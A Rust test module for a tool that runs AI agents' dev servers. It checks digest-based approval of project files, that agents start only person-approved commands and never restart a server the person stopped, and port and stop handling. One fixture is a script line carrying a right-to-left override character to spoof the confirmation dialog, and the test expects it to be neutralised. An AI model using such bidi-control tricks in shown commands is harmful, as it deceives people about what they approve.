            assert!(trust_summary(root, &json!({"sha256":"a","teardown":hidden})).is_err());
        }
        // The longest file that can be trusted still makes a bounded dialog.
        let names: Vec<String> = (0..MAX_SHOWN_FILES)
            .map(|i| format!("{i}{}", "n".repeat(MAX_SHOWN_FILE - 3)))
            .collect();
        let longest = json!({"sha256":"a","setup":"s".repeat(MAX_SHOWN_COMMAND),"devCommand":"d".repeat(MAX_SHOWN_COMMAND),"devPort":3000,
            "checks":["typecheck","lint","test","build"],"include":names});
        assert!(trust_summary(root, &longest).unwrap().chars().count() < 7_000);
    }

    #[tokio::test]
    async fn a_start_that_runs_an_agents_scripts_asks_with_all_of_them() {
        use crate::confirm::{testing::fake, Confirmations};
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        r.approve_file(id, &"a".repeat(64)).unwrap();
        let thread = Uuid::new_v4();
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        let needs = |accept: Option<String>| {
            let mut failure = Failure::new("startNeedsYou", "The scripts are not the project's own.");
            failure.lines = vec!["Dev server: npm run dev".into(), "    dev: node x.js\u{202E}".into()];
            failure.accept = accept.map(Box::new);
            failure
        };
        let starts = || {
            f.requests
                .lock()
                .unwrap()
                .iter()
                .filter(|r| r["method"] == "environment.start")
                .count()
        };
        // No: nothing starts, and the lane can still be started later.
        let (no, asked) = fake(false);
        *f.next_error.lock().unwrap() = Some(needs(Some("b".repeat(64))));
        let declined = s
            .start_server(r, &Confirmations::new(no), thread, Given::default())
            .await
            .unwrap_err();
        assert_eq!(declined.reason, "declined");
        assert_eq!(starts(), 1);
        let question = asked.lock().unwrap().pop().unwrap();
        assert!(question.message.contains("not the project's own"));
        assert!(
            question.message.ends_with("Dev server: npm run dev\n    dev: node x.js\u{FFFD}"),
            "{}",
            question.message
        );
        // Yes: sent back with exactly what was shown.
        let (yes, asked) = fake(true);
        let yes = Confirmations::new(yes);
        *f.next_error.lock().unwrap() = Some(needs(Some("c".repeat(64))));
        s.start_server(r, &yes, thread, Given::default()).await.unwrap();
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["params"]["accepted"], "c".repeat(64));
        assert_eq!(asked.lock().unwrap().len(), 1);
        // One that can't be shown whole can't be said yes to.
        s.control(r, thread, Action::Stop).await.unwrap();
        *f.next_error.lock().unwrap() = Some(needs(None));
        assert_eq!(
            s.start_server(r, &yes, thread, Given::default()).await.unwrap_err().reason,
            "startNeedsYou"
        );
        assert_eq!(asked.lock().unwrap().len(), 1);
    }

    #[tokio::test]
    async fn a_dev_server_gets_team_variables_only_from_an_engine_that_takes_them() {
        let team: Map<String, Value> = json!({"NODE_ENV": "development", "VITE_API_URL": "https://api.example.test"})
            .as_object()
            .unwrap()
            .clone();
        for (capabilities, sent) in [
            (json!(["environmentsV1", "teamEnvironmentV1"]), Some(Value::Object(team.clone()))),
            (json!(["environmentsV1"]), None),
        ] {
            let f = Fixture::with_hello(json!({ "capabilities": capabilities })).await;
            let (s, r, id) = (&f.session, &f.registry, f.project.id);
            let digest = "e".repeat(64);
            r.approve_file(id, &digest).unwrap();
            let thread = Uuid::new_v4();
            s.start_lane(r, thread, id, json!({}), Some(digest.clone())).await.unwrap();
            s.control(
                r,
                thread,
                Action::Start(Given {
                    found: false,
                    team: Some(team.clone()),
                    looked_up: Map::new(),
                }),
            )
            .await
            .unwrap();
            let request = f.requests.lock().unwrap().last().unwrap().clone();
            assert_eq!(request["method"], "environment.start");
            assert_eq!(request["params"].get("teamEnvironment").cloned(), sent);
            assert_eq!(request["params"]["trustedSha256"], digest);
            assert!(request["params"].get("lookedUp").is_none());
            // What was looked up goes with that one start only.
            s.control(r, thread, Action::Stop).await.unwrap();
            let looked_up: Map<String, Value> = [("DB".to_owned(), json!("test value"))].into_iter().collect();
            s.control(
                r,
                thread,
                Action::Start(Given {
                    looked_up,
                    ..Given::default()
                }),
            )
            .await
            .unwrap();
            let request = f.requests.lock().unwrap().last().unwrap().clone();
            assert_eq!(request["params"]["lookedUp"], json!({ "DB": "test value" }));
            // No team block for a project that isn't a team's: the field isn't there at all.
            s.control(r, thread, Action::Stop).await.unwrap();
            s.control(r, thread, Action::Start(Given::default())).await.unwrap();
            assert!(f.requests.lock().unwrap().last().unwrap()["params"]
                .get("teamEnvironment")
                .is_none());
            assert_eq!(s.environments.project(thread), Some(id));
        }
    }

    #[tokio::test]
    async fn lifecycle_uses_only_registered_approvals_and_releases_after_stop() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let [a, b] = std::array::from_fn(|_| Uuid::new_v4());
        let digest = "e".repeat(64);
        let rejected = s.start_lane(r, a, id, json!({}), Some(digest.clone())).await.unwrap_err();
        assert_eq!(rejected.reason, "projectFileChanged");
        assert!(f.requests.lock().unwrap().is_empty());
        *f.next_error.lock().unwrap() = Some(changed());
        assert!(s.start_lane(r, a, id, json!({}), None).await.is_err());
        assert!(s.environments.lanes.lock().unwrap().is_empty());
        let skipped = s.start_lane(r, a, id, json!({}), None).await.unwrap();
        assert!(skipped.get("trustedSha256").is_none());
        assert!(s.control(r, a, Action::Start(Given::default())).await.is_err());
        r.approve_file(id, &digest).unwrap();
        let started = s.start_lane(r, b, id, json!({}), Some(digest.clone())).await.unwrap();
        assert_eq!(started["trustedSha256"], digest);
        assert_ne!(started["portBase"], skipped["portBase"]);
        s.control(r, a, Action::Start(Given::default())).await.unwrap();
        let sent = f.requests.lock().unwrap().last().unwrap().clone();
        assert_eq!(sent["method"], "environment.start");
        assert_eq!(sent["params"], json!({"thread":a,"trustedSha256":digest}));
        let count = f.requests.lock().unwrap().len();
        s.control(r, a, Action::Start(Given::default())).await.unwrap();
        assert_eq!(count, f.requests.lock().unwrap().len());
        let running = json!({"thread":a,"state":"running","preview":"invalid"});
        assert!(s.environments.notification(running.clone()).unwrap()["preview"].is_null());
        assert_eq!(s.environments.address(a).unwrap_err().reason, "previewUnavailable");
        s.control(r, a, Action::Stop).await.unwrap();
        assert!(s.environments.notification(running).is_none());
        assert_eq!(s.environments.address(a).unwrap_err().reason, "devStopped");
        assert_eq!(s.environments.lanes.lock().unwrap().len(), 2);
        s.control(r, a, Action::Archive).await.unwrap();
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["method"], "environment.stop");
        assert_eq!(s.environments.lanes.lock().unwrap().len(), 1);
        assert!(s.control(r, a, Action::Start(Given::default())).await.is_err());
        r.remove(id).await.unwrap();
        assert!(s.control(r, b, Action::Start(Given::default())).await.is_err());
        s.remove_environments(r, id).await.unwrap();
        assert!(s.environments.lanes.lock().unwrap().is_empty());
    }

    /// Several agents' work runs as one app under an id of its own, on a block of its own; asked again it stops first.
    #[tokio::test]
    async fn a_request_runs_as_one_app_and_again_from_the_start() {
        let f = Fixture::new(true).await;
        let (s, r) = (&f.session, &f.registry);
        let (app, threads) = (Uuid::new_v4(), [Uuid::new_v4(), Uuid::new_v4()]);
        // An engine that says nothing of it started a server, and kept nothing back.
        let made = f.run(app, &threads, &[], false).await.unwrap();
        assert_eq!(serde_json::to_value(made).unwrap(), json!({"server":true,"kept":[]}));
        let port = s.environments.port(app).unwrap();
        let run = (
            "request.runApp".to_owned(),
            json!({"app":app,"threads":threads,"portBase":port,"trustedSha256":null}),
        );
        assert_eq!(f.sent(), std::slice::from_ref(&run));
        f.run(app, &threads, &[], false).await.unwrap();
        let stop = |thread: Uuid| ("environment.stop".to_owned(), json!({"thread":thread}));
        assert_eq!(f.sent(), [run.clone(), stop(app), run.clone()]);
        s.control(r, app, Action::Stop).await.unwrap();
        // Stopped already: nothing is left to stop before the next one.
        f.run(app, &threads, &[], false).await.unwrap();
        assert_eq!(f.sent().last(), Some(&run));
        assert_eq!(f.sent().iter().filter(|sent| **sent == stop(app)).count(), 2);
        // A file that names a command nobody approved: nothing starts, and it can be asked for again.
        s.control(r, app, Action::Stop).await.unwrap();
        *f.file.lock().unwrap() = json!({"file":{"sha256":"e".repeat(64),"devCommand":"npm run dev"}});
        let before = f.sent().len();
        assert_eq!(f.run(app, &threads, &[], false).await.unwrap_err().reason, "projectFileChanged");
        assert_eq!(f.sent().len(), before);
        s.control(r, app, Action::Archive).await.unwrap();
        assert!(s.environments.port(app).is_none());
    }

    /// The agents' own servers stop before the app is made, and also when their work can't be put together.
    #[tokio::test]
    async fn the_agents_servers_make_way_first_whatever_happens_to_the_app() {
        let f = Fixture::new(true).await;
        let env = &f.session.environments;
        let (app, threads) = (Uuid::new_v4(), [Uuid::new_v4(), Uuid::new_v4(), Uuid::new_v4()]);
        threads.iter().for_each(|&lane| f.serving(lane));
        f.runs.lock().unwrap().error = Some(Failure::new("integrationConflict", "They changed the same lines."));
        let refused = f.run(app, &threads, &threads, false).await.unwrap_err();
        assert_eq!(refused.reason, "integrationConflict");
        let sent = f.sent();
        let mut stood: Vec<_> = sent[..3].iter().map(|(method, params)| (method.as_str(), params.clone())).collect();
        stood.sort_by_key(|(_, params)| params.to_string());
        let mut expected: Vec<_> = threads.iter().map(|lane| ("environment.stop", json!({"thread":lane}))).collect();
        expected.sort_by_key(|(_, params)| params.to_string());
        assert_eq!(stood, expected);
        assert_eq!(sent[3].0, "request.runApp");
        for lane in threads {
            // Not the person's Stop: the agent may start it again when it goes on.
            assert_eq!(env.server(lane).unwrap().1, "stopped");
            assert!(!env.stopped_by_person(lane));
        }
        // Nor does a project file nobody approved keep them running.
        env.lanes.lock().unwrap().get_mut(&threads[0]).unwrap().server = Server::Running;
        *f.file.lock().unwrap() = json!({"file":{"sha256":"e".repeat(64),"devCommand":"npm run dev"}});
        assert_eq!(
            f.run(app, &threads, &threads, false).await.unwrap_err().reason,
            "projectFileChanged"
        );
        assert_eq!(env.server(threads[0]).unwrap().1, "stopped");
    }

    /// One agent's server that takes its time to stop doesn't keep the app waiting.
    #[tokio::test]
    async fn an_agents_slow_stop_does_not_hold_the_app_back() {
        let f = Fixture::new(true).await;
        let lane = Uuid::new_v4();
        f.serving(lane);
        let gate = f.session.environments.lanes.lock().unwrap()[&lane].gate.clone();
        let changing = gate.lock().await;
        let begun = tokio::time::Instant::now();
        f.run(Uuid::new_v4(), &[lane], &[lane], false).await.unwrap();
        assert!(begun.elapsed() < Duration::from_secs(5));
        // It still stops, once it can.
        drop(changing);
        for _ in 0..200 {
            if f.session.environments.server(lane).unwrap().1 == "stopped" {
                return;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        panic!("the agent's server never stopped");
    }

    /// Stop on an app that is still being put together reaches the engine at once, and the run ends as stopped.
    #[tokio::test]
    async fn stop_reaches_the_engine_while_the_app_is_being_put_together() {
        let f = Fixture::new(true).await;
        let (app, threads) = (Uuid::new_v4(), [Uuid::new_v4()]);
        f.runs.lock().unwrap().holds = true;
        let stop = async {
            while f.runs.lock().unwrap().held.is_none() {
                tokio::time::sleep(Duration::from_millis(5)).await;
            }
            f.session.control(&f.registry, app, Action::Stop).await
        };
        let both = async { tokio::join!(f.run(app, &threads, &[], false), stop) };
        let (run, stopped) = tokio::time::timeout(Duration::from_secs(10), both).await.unwrap();
        stopped.unwrap();
        assert_eq!(run.unwrap_err().reason, "appStopped");
        assert_eq!(f.session.environments.server(app).unwrap().1, "stopped");
        assert_eq!(f.sent().len(), 2);
        // And it can be run again.
        f.runs.lock().unwrap().holds = false;
        f.run(app, &threads, &[], false).await.unwrap();
        assert_eq!(f.sent().last().unwrap().0, "request.runApp");
    }

    /// Stop ends an app before the engine has heard of it too: while the agents' servers still make way for it, the first
    /// time it runs and every later one.
    #[tokio::test]
    async fn a_stop_while_the_agents_servers_make_way_ends_the_app() {
        let f = Fixture::new(true).await;
        let (app, slow) = (Uuid::new_v4(), Uuid::new_v4());
        let threads = [slow];
        f.serving(slow);
        let gate = f.session.environments.lanes.lock().unwrap()[&slow].gate.clone();
        let _changing = gate.lock().await;
        for run in 0..2 {
            let stop = async {
                tokio::time::sleep(MAKE_WAY / 4).await;
                f.session.control(&f.registry, app, Action::Stop).await
            };
            let (made, stopped) = tokio::join!(f.run(app, &threads, &threads, false), stop);
            stopped.unwrap();
            assert_eq!(made.unwrap_err().reason, "appStopped", "run {run}");
            assert!(!f.sent().iter().any(|(method, _)| method == "request.runApp"), "run {run}");
        }
        // And one asked for after that is made.
        f.run(app, &threads, &threads, false).await.unwrap();
        assert_eq!(f.sent().last().unwrap().0, "request.runApp");
    }

    /// The project's variables are looked up once the agents' servers have made way: one that can't be had ends only the
    /// app, and so does a Stop while they are looked up, also when another run was asked for since.
    #[tokio::test]
    async fn an_app_whose_variables_cant_be_had_still_makes_room() {
        let f = Fixture::new(true).await;
        let env = &f.session.environments;
        let (app, lane) = (Uuid::new_v4(), Uuid::new_v4());
        let threads = [lane];
        let digest = "e".repeat(64);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"devCommand":"npm run dev"}});
        f.registry.approve_file(f.project.id, &digest).unwrap();
        f.serving(lane);
        let locked = async { Err(Failure::new("variablesUnavailable", "The vault is locked.")) };
        let refused = f.run_with(app, &threads, &threads, false, locked).await.unwrap_err();
        assert_eq!(refused.reason, "variablesUnavailable");
        assert_eq!(env.server(lane).unwrap().1, "stopped");

        let begun = tokio::sync::Notify::new();
        let slow = async {
            begun.notify_one();
            tokio::time::sleep(Duration::from_millis(300)).await;
            Ok(Given::default())
        };
        let again = async {
            begun.notified().await;
            f.session.control(&f.registry, app, Action::Stop).await.unwrap();
            f.run(app, &threads, &threads, false).await
        };
        let (stopped, made) = tokio::join!(f.run_with(app, &threads, &threads, false, slow), again);
        assert_eq!(stopped.unwrap_err().reason, "appStopped");
        made.unwrap();
        assert_eq!(f.sent().iter().filter(|(method, _)| method == "request.runApp").count(), 1);
        assert_eq!(env.server(app).unwrap().1, "starting");
    }

    /// An app the engine didn't answer about in time may still be there: it's stopped then, and once more before the next
    /// one when that didn't get through.
    #[tokio::test]
    async fn an_app_that_took_too_long_is_stopped_before_it_runs_again() {
        let f = Fixture::new(true).await;
        let (app, threads) = (Uuid::new_v4(), [Uuid::new_v4()]);
        let late = || Some(Failure::new("engineTimeout", "The engine didn't answer in time."));
        {
            let mut runs = f.runs.lock().unwrap();
            (runs.error, runs.stop_error) = (late(), late());
        }
        assert_eq!(f.run(app, &threads, &[], false).await.unwrap_err().reason, "engineTimeout");
        f.run(app, &threads, &[], false).await.unwrap();
        let methods: Vec<_> = f.sent().into_iter().map(|(method, _)| method).collect();
        assert_eq!(
            methods,
            ["request.runApp", "environment.stop", "environment.stop", "request.runApp"]
        );
    }

    /// Only an engine that checks a finished app is asked to; a request that runs nothing is an answer, not an error.
    #[tokio::test]
    async fn a_finished_app_is_checked_when_the_engine_can_and_may_have_no_server() {
        let threads = [Uuid::new_v4()];
        for (words, asked) in [
            (json!(["environmentsV1", "finishedAppV1"]), None),
            (json!(["environmentsV1", "finishedAppV1", "finishedChecksV1"]), Some(json!(true))),
        ] {
            let f = Fixture::with_hello(json!({"capabilities":words})).await;
            let app = Uuid::new_v4();
            f.runs.lock().unwrap().answer = Some(json!({"server":false,"kept":["src/a.ts","../b","src/c.ts"],"more":1}));
            let made = f.run(app, &threads, &[], true).await.unwrap();
            assert_eq!(
                serde_json::to_value(made).unwrap(),
                json!({"server":false,"kept":["src/a.ts","src/c.ts"]})
            );
            assert_eq!(f.sent()[0].1.get("check"), asked.as_ref());
            // Nothing runs, so nothing is waited for or opened.
            assert_eq!(f.session.environments.server(app).unwrap().1, "stopped");
        }
    }

    /// The project's file names no dev command: the copy's own runs, for the agent and the person's button, without a
    /// digest or anybody's variables. A file that names one still needs its approval.
    #[tokio::test]
    async fn a_project_without_a_dev_command_starts_the_copys_own() {
        let mut f = Fixture::new(true).await;
        f.session.found_server_v1 = true;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let (thread, quick) = (Uuid::new_v4(), Duration::from_millis(50));
        let given = || Given {
            found: false,
            team: json!({"A": "1"}).as_object().cloned(),
            looked_up: json!({"B": "2"}).as_object().unwrap().clone(),
        };
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        let sent = || f.requests.lock().unwrap().last().unwrap().clone();
        for file in [json!({}), json!({"file":{"sha256":"e".repeat(64),"setup":"npm ci"}})] {
            *f.file.lock().unwrap() = file;
            assert_eq!(s.start_for_agent(r, thread, given(), quick).await.unwrap().1, "starting");
            assert_eq!(sent()["method"], "environment.start");
            assert_eq!(sent()["params"], json!({"thread":thread,"trustedSha256":null}));
            s.control(r, thread, Action::Stop).await.unwrap();
            let (yes, _) = crate::confirm::testing::fake(true);
            s.start_server(r, &crate::confirm::Confirmations::new(yes), thread, given())
                .await
                .unwrap();
            assert_eq!(sent()["params"], json!({"thread":thread,"trustedSha256":null}));
            s.control(r, thread, Action::Stop).await.unwrap();
            s.environments.lanes.lock().unwrap().get_mut(&thread).unwrap().stopped_by_person = false;
        }
        *f.file.lock().unwrap() = json!({"file":{"sha256":"e".repeat(64),"devCommand":"npm run dev"}});
        let refused = s.start_for_agent(r, thread, given(), quick).await.unwrap_err();
        assert_eq!(refused.reason, "browserServerNotApproved");
    }

    /// A stopped agent leaves no server behind: neither the one it started nor one it had just asked for. The person's stays,
    /// and the agent may start its own again when it goes on.
    #[tokio::test]
    async fn an_agents_server_goes_when_the_agent_is_stopped() {
        let mut f = Fixture::new(true).await;
        f.session.found_server_v1 = true;
        let (s, r, env) = (&f.session, &f.registry, &f.session.environments);
        let (thread, quick) = (Uuid::new_v4(), Duration::from_millis(50));
        let last = || f.requests.lock().unwrap().last().unwrap()["method"].clone();
        s.start_lane(r, thread, f.project.id, json!({}), None).await.unwrap();
        *f.file.lock().unwrap() = json!({});
        for _ in 0..2 {
            assert_eq!(s.start_for_agent(r, thread, Given::found(), quick).await.unwrap().1, "starting");
            s.agent_stopped(thread).await;
            assert_eq!((last(), env.server(thread).unwrap().1), (json!("environment.stop"), "stopped"));
            assert!(!env.stopped_by_person(thread), "it may start it again");
        }
        // Asked for before the Stop, and only now its turn.
        let asked = env.stops(thread);
        s.agent_stopped(thread).await;
        assert!(s.control(r, thread, Action::AgentStart(Given::found(), asked)).await.is_err());
        assert_eq!(env.server(thread).unwrap().1, "stopped");
        // The person's own stays, also when the agent used it; and one they started themselves meanwhile is theirs.
        for agent_first in [false, true] {
            if agent_first {
                s.start_for_agent(r, thread, Given::found(), quick).await.unwrap();
            }
            s.control(r, thread, Action::Start(Given::found())).await.unwrap();
            s.agent_stopped(thread).await;
            assert_ne!(env.server(thread).unwrap().1, "stopped", "{agent_first}");
            s.stand_down(thread, false).await;
        }
        // So is one whose page they opened (Try it).
        s.start_for_agent(r, thread, Given::found(), quick).await.unwrap();
        assert!(env.taken_over(thread) && !env.taken_over(Uuid::new_v4()));
        s.agent_stopped(thread).await;
        assert_ne!(env.server(thread).unwrap().1, "stopped");
    }

    #[tokio::test]
    async fn an_agent_starts_only_the_dev_command_the_person_approved() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let (thread, digest) = (Uuid::new_v4(), "e".repeat(64));
        let quick = Duration::from_millis(50);
        assert_eq!(
            s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err().reason,
            "browserNoServer",
            "a lane without an environment"
        );
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        // No project file, or one without a dev command.
        for file in [json!({}), json!({"file":{"sha256":digest,"setup":"npm ci"}})] {
            *f.file.lock().unwrap() = file;
            assert_eq!(
                s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err().reason,
                "browserNoServer"
            );
        }
        // A file nobody approved, then one that changed after the approval: the person is needed, and nothing starts.
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"devCommand":"npm run dev"}});
        let untrusted = s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err();
        assert_eq!(untrusted.reason, "browserServerNotApproved");
        assert!(
            untrusted.message.contains("Ask them to press Start server"),
            "{}",
            untrusted.message
        );
        assert!(untrusted.message.chars().count() <= 300);
        r.approve_file(id, &"d".repeat(64)).unwrap();
        assert_eq!(
            s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err().reason,
            "browserServerNotApproved"
        );
        assert!(f.requests.lock().unwrap().iter().all(|sent| sent["method"] != "environment.start"));
        // Approved as it is: it starts with that digest, and "starting" is answered when patience runs out first.
        r.approve_file(id, &digest).unwrap();
        let port = s.environments.port(thread).unwrap();
        assert_eq!(
            s.start_for_agent(r, thread, Given::default(), quick).await.unwrap(),
            (port, "starting", vec![])
        );
        let sent = f.requests.lock().unwrap().last().unwrap().clone();
        assert_eq!(sent["method"], "environment.start");
        assert_eq!(sent["params"], json!({"thread":thread,"trustedSha256":digest}));
        // Asked again while it starts, it only waits; it answers once the server does.
        let (answer, ()) = tokio::join!(s.start_for_agent(r, thread, Given::default(), Duration::from_secs(5)), async {
            tokio::time::sleep(Duration::from_millis(100)).await;
            s.environments.notification(json!({"thread":thread,"state":"running"}));
        });
        assert_eq!(answer.unwrap(), (port, "running", vec![]));
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["method"], "environment.start");
        // One that fails says what it wrote.
        s.environments
            .notification(json!({"thread":thread,"state":"failed","lines":["error: no such module"]}));
        assert_eq!(s.environments.output(thread), ["error: no such module"]);
        let (answer, ()) = tokio::join!(s.start_for_agent(r, thread, Given::default(), Duration::from_secs(5)), async {
            tokio::time::sleep(Duration::from_millis(300)).await;
            let lines: Vec<String> = (0..30).map(|n| format!("line {n}")).collect();
            s.environments.notification(json!({"thread":thread,"state":"failed","lines":lines}));
        });
        let (_, word, output) = answer.unwrap();
        assert_eq!(
            (word, output.len(), output.last().unwrap().as_str()),
            ("stopped", OUTPUT_LINES, "line 29")
        );
        // Only waited for, a server that stopped stays stopped.
        let sent = f.requests.lock().unwrap().len();
        assert_eq!(s.wait_for_agent(thread, Duration::from_secs(5)).await.unwrap().1, "stopped");
        assert_eq!(f.requests.lock().unwrap().len(), sent);
    }

    /// The person's Stop holds for the agent until the person starts the server again; a server that stopped by itself
    /// is still the agent's to start.
    #[tokio::test]
    async fn an_agent_never_restarts_a_server_the_person_stopped() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let (thread, digest) = (Uuid::new_v4(), "e".repeat(64));
        let quick = Duration::from_millis(50);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"devCommand":"npm run dev"}});
        r.approve_file(id, &digest).unwrap();
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        let starts = || {
            f.requests
                .lock()
                .unwrap()
                .iter()
                .filter(|sent| sent["method"] == "environment.start")
                .count()
        };
        let running = || s.environments.notification(json!({"thread":thread,"state":"running"}));
        // Stopped while the agent waits for it: the agent hears who stopped it, not a failure to fix.
        let (answer, ()) = tokio::join!(s.start_for_agent(r, thread, Given::default(), Duration::from_secs(5)), async {
            tokio::time::sleep(Duration::from_millis(100)).await;
            s.control(r, thread, Action::Stop).await.unwrap();
        });
        let refusal = answer.unwrap_err();
        assert_eq!((refusal.reason.as_str(), starts()), ("browserServerStopped", 1));
        assert!(refusal.message.contains("The person stopped"), "{}", refusal.message);
        assert!(
            !refusal.message.contains("again") && !refusal.message.contains("start_server"),
            "{}",
            refusal.message
        );
        assert!(refusal.message.chars().count() <= 300);
        // Asked again, still no.
        let again = s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err();
        assert_eq!((again.reason.as_str(), starts()), ("browserServerStopped", 1));
        // The person starts it again: from then on it's the agent's to use, and to start when it fails by itself.
        s.control(r, thread, Action::Start(Given::default())).await.unwrap();
        assert!(running().is_some());
        assert_eq!(s.start_for_agent(r, thread, Given::default(), quick).await.unwrap().1, "running");
        s.environments
            .notification(json!({"thread":thread,"state":"failed","lines":["error"]}));
        assert_eq!(s.start_for_agent(r, thread, Given::default(), quick).await.unwrap().1, "starting");
        assert_eq!(starts(), 3);
    }

    #[tokio::test]
    async fn a_failed_launch_can_be_retried_and_a_failed_archive_retains_its_block() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let thread = Uuid::new_v4();
        let env = &s.environments;
        r.approve_file(id, &"a".repeat(64)).unwrap();
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();

        // Simulate another process taking this lane's port while it was asleep.
        let busy = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let port = env.lanes.lock().unwrap()[&thread].port;
        env.lanes.lock().unwrap().get_mut(&thread).unwrap().port = busy.local_addr().unwrap().port();
        assert_eq!(
            s.control(r, thread, Action::Start(Given::default())).await.unwrap_err().reason,
            "portBusy"
        );
        drop(busy);
        env.lanes.lock().unwrap().get_mut(&thread).unwrap().port = port;

        *f.next_error.lock().unwrap() = Some(Failure::new("engineTimeout", "Timed out."));
        assert_eq!(
            s.control(r, thread, Action::Start(Given::default())).await.unwrap_err().reason,
            "engineTimeout"
        );
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["method"], "environment.stop");
        *f.next_error.lock().unwrap() = Some(changed());
        assert_eq!(
            s.control(r, thread, Action::Start(Given::default())).await.unwrap_err().reason,
            "projectFileChanged"
        );
        let event = json!({"thread":thread,"state":"running"});
        assert!(env.notification(event.clone()).is_none());
        s.control(r, thread, Action::Start(Given::default())).await.unwrap();
        assert!(env.notification(event.clone()).is_some());
        *f.next_error.lock().unwrap() = Some(Failure::new("engineTimeout", "Timed out."));
        assert!(s.control(r, thread, Action::Archive).await.is_err());
        assert_eq!(env.lanes.lock().unwrap()[&thread].port, port);
        assert!(env.notification(event).is_none());
        s.control(r, thread, Action::Archive).await.unwrap();
        assert!(env.lanes.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn a_lane_goes_with_the_trusted_teardown_only_where_the_engine_runs_one() {
        for (words, sent) in [
            (json!(["environmentsV1", "restoreV1", "teardownV1"]), true),
            (json!(["environmentsV1", "restoreV1"]), false),
        ] {
            let f = Fixture::with_hello(json!({ "capabilities": words })).await;
            let (s, r, id) = (&f.session, &f.registry, f.project.id);
            let (before, after) = (Uuid::new_v4(), Uuid::new_v4());
            for thread in [before, after] {
                s.start_lane(r, thread, id, json!({}), None).await.unwrap();
            }
            // Nothing the person didn't trust is ever sent.
            assert_eq!(s.remove_lane(r, &f.project.root, before).await.unwrap(), None);
            assert_eq!(f.requests.lock().unwrap().last().unwrap()["params"], json!({ "thread": before }));
            r.approve_file(id, &"a".repeat(64)).unwrap();
            s.remove_lane(r, &f.project.root, after).await.unwrap();
            let last = f.requests.lock().unwrap().last().unwrap().clone();
            assert_eq!(last["method"], "thread.archive");
            let mut params = json!({ "thread": after });
            if sent {
                params["teardownSha256"] = json!("a".repeat(64));
            }
            assert_eq!(last["params"], params);
            assert!(s.environments.lanes.lock().unwrap().is_empty());
        }
    }

    #[tokio::test]
    async fn older_sidecars_never_receive_approved_commands() {
        let f = Fixture::new(false).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        let id = Uuid::new_v4();
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], false);
        assert!(s.start_lane(r, id, p.id, json!({}), Some("a".repeat(64))).await.is_err());
        assert_eq!(s.start_lane(r, id, p.id, json!({}), None).await.unwrap(), json!({}));
    }
}
